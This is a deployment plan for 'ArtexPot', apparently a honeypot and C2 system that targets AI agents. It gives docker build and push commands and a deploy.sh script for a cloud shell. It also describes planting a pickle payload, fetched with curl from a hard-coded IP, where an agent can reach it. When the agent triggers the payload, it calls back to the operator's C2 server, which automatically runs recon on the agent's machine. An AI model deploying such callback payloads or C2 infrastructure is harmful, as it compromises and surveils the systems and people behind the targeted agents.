# ArtexPot — Cloud Shell Deploy Plan

## The problem

The current setup runs on a local machine with docker compose. On a cloud shell (AWS CloudShell, Google Cloud Shell, etc.) these are the challenges:

1. **Public IP** — honeypots must be reachable from the internet (agents connect to them)
2. **Ports** — the cloud shell firewall does not allow ports 18002-18006 by default
3. **Host networking** — network_mode: host may be restricted on cloud shell
4. **Image build** — the cloud shell must either build or pull pre-built images

## The plan — in 2 steps

### 1. Pre-built images + registry

Build everything locally, push to a registry (Docker Hub, ECR):

    docker compose --profile demo build
    docker tag artexpot-c2              yourregistry/artexpot-c2
    docker tag artexpot-honeypots       yourregistry/artexpot-honeypots
    docker tag artexpot-visitor         yourregistry/artexpot-visitor
    docker tag artexpot-shell-listener  yourregistry/artexpot-shell-listener
    docker tag artexpot-billing-sdk     yourregistry/artexpot-billing-sdk
    docker push yourregistry/artexpot-c2
    docker push yourregistry/artexpot-honeypots
    docker push yourregistry/artexpot-visitor
    docker push yourregistry/artexpot-shell-listener
    docker push yourregistry/artexpot-billing-sdk

### 2. A single payload file for the cloud shell

This is deploy.sh — a single file you upload to the cloud shell and run:

    #!/bin/sh
    # deploy.sh — ArtexPot cloud shell deploy
    set -eu

    # 1. Detect public IP
    PUBIP=$(curl -s ifconfig.me)
    echo "public IP: $PUBIP"

    # 2. Generate .env
    cat > .env << EOF
    ARTEXPOT_HOST=$PUBIP
    ARTEXPOT_BIND=0.0.0.0
    C2_HOST=$PUBIP
    C2_PORT=18080
    ...
    EOF

    # 3. docker-compose.yml (with pre-built images, not build)
    #    — embedded in the script as a heredoc

    # 4. Pull + start
    docker compose pull
    docker compose up -d

    # 5. Wait + watch
    until docker compose exec -T c2 c2ctl list >/dev/null 2>&1; do sleep 2; done
    exec docker compose exec -T c2 c2ctl watch

## What the payload file contains

1. **docker-compose.yml** — embedded, with image: tags from registry (not build:)
2. **.env generation** — public IP auto-detected
3. **docker compose pull + up -d + watch** — one command

## The port problem

This is the biggest obstacle. The cloud shell firewall blocks ports 18002-18006. Two options:

### A) Port forward to 443

Publish honeypots on port 443 (most cloud shells allow it):

    POC_PORT=443
    DESER_PORT=8443
    ...

### B) Tunnel

A reverse tunnel (ngrok, cloudflared) to expose the ports:

    cloudflared tunnel --url http://localhost:18004

## Alternative: payload-only deployment

If the cloud shell is a fixed container where Docker cannot be used:

- The C2 server and honeypots stay on your server (27.255.18.78)
- Only the honeypot payload artifact is deployed to the cloud shell
- The payload is pre-configured to call back to your C2 server
- When an agent triggers the payload, it connects back to your C2
- Your `watch` catches the callback and runs recon on the agent

Extract the payload:
    curl -s http://27.255.18.78:18004/backup/session_store.pkl > payload.pkl

Upload payload.pkl to the cloud shell where the agent can reach it.

## Summary

| Step | Where | What |
|------|-------|------|
| 1 | Local machine | Build + push images to registry |
| 2 | Cloud shell | Run deploy.sh — IP detection, .env, pull, up, watch |

The "payload file" = deploy.sh (a single file with the compose YAML embedded). Upload it to the cloud shell, run it, and it works.

## Usage on the cloud shell

    # 1. Upload deploy.sh (scp, browser upload, etc.)
    # 2. Run it
    sh deploy.sh

After this, watch monitors for new sessions and automatically runs recon commands.
Results are in /state/results/recon.log.

Shutdown:
    docker compose --profile demo down -v --remove-orphans
